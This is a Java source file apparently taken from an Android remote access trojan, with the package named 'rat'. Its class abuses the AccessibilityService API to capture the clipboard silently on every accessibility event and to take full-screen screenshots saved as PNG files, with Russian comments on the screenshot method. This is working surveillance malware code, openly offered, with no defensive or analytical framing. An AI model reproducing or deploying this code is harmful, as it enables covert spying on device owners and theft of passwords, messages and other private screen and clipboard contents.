package com.example.rat;

import android.accessibilityservice.AccessibilityService;
import android.content.ClipboardManager;
import android.content.Context;
import android.content.Intent;
import android.content.SharedPreferences;
import android.graphics.Bitmap;
import android.hardware.HardwareBuffer;
import android.os.Build;
import android.view.Display;
import android.view.accessibility.AccessibilityEvent;
import java.io.File;
import java.io.FileOutputStream;

public class ClipboardAccessibilityService extends AccessibilityService {

    private static ClipboardAccessibilityService instance;

    public static ClipboardAccessibilityService getInstance() {
        return instance;
    }

    public interface ScreenCallback {
        void onDone(File file);
    }

    @Override
    public void onServiceConnected() {
        super.onServiceConnected();
        instance = this;
        getSharedPreferences("rat", MODE_PRIVATE).edit()
            .putBoolean("acc_enabled", true).apply();
        saveClipboard();
    }

    @Override
    public void onAccessibilityEvent(AccessibilityEvent event) {
        saveClipboard();
    }

    @Override
    public void onInterrupt() {}

    @Override
    public boolean onUnbind(Intent intent) {
        instance = null;
        getSharedPreferences("rat", MODE_PRIVATE).edit()
            .putBoolean("acc_enabled", false).apply();
        return super.onUnbind(intent);
    }

    private void saveClipboard() {
        try {
            ClipboardManager cm = (ClipboardManager) getSystemService(Context.CLIPBOARD_SERVICE);
            if (cm == null) return;
            if (cm.getPrimaryClip() == null || cm.getPrimaryClip().getItemCount() == 0) return;
            CharSequence t = cm.getPrimaryClip().getItemAt(0).coerceToText(this);
            if (t == null || t.length() == 0) return;
            SharedPreferences prefs = getSharedPreferences("rat", MODE_PRIVATE);
            String cur = t.toString();
            String prev = prefs.getString("clipboard", "");
            if (!cur.equals(prev)) {
                prefs.edit().putString("clipboard", cur).apply();
            }
        } catch (Exception ignored) {}
    }

    /**
     * Скриншот экрана. Работает на Android 11+ (API 30+).
     * Результат — PNG-файл в getExternalFilesDir(null).
     * Callback вызывается на main-потоке.
     */
    public void takeScreen(final ScreenCallback callback) {
        if (Build.VERSION.SDK_INT < 30) {
            callback.onDone(null);
            return;
        }
        try {
            int displayId = Display.DEFAULT_DISPLAY;
            try {
                if (getDisplay() != null) displayId = getDisplay().getDisplayId();
            } catch (Exception ignored) {}

            takeScreenshot(displayId, getMainExecutor(), new TakeScreenshotCallback() {
                @Override
                public void onSuccess(ScreenshotResult result) {
                    File file = null;
                    try {
                        HardwareBuffer hb = result.getHardwareBuffer();
                        Bitmap bmp = Bitmap.wrapHardwareBuffer(hb, result.getColorSpace());
                        if (bmp != null) {
                            Bitmap soft = bmp.copy(Bitmap.Config.ARGB_8888, false);
                            bmp.recycle();
                            if (soft != null) {
                                file = new File(getExternalFilesDir(null),
                                    "screen_" + System.currentTimeMillis() + ".png");
                                FileOutputStream fos = new FileOutputStream(file);
                                soft.compress(Bitmap.CompressFormat.PNG, 100, fos);
                                fos.close();
                                soft.recycle();
                            }
                        }
                        hb.close();
                    } catch (Exception e) {
                        file = null;
                    }
                    callback.onDone(file);
                }

                @Override
                public void onFailure(int errorCode) {
                    callback.onDone(null);
                }
            });
        } catch (Exception e) {
            callback.onDone(null);
        }
    }
}
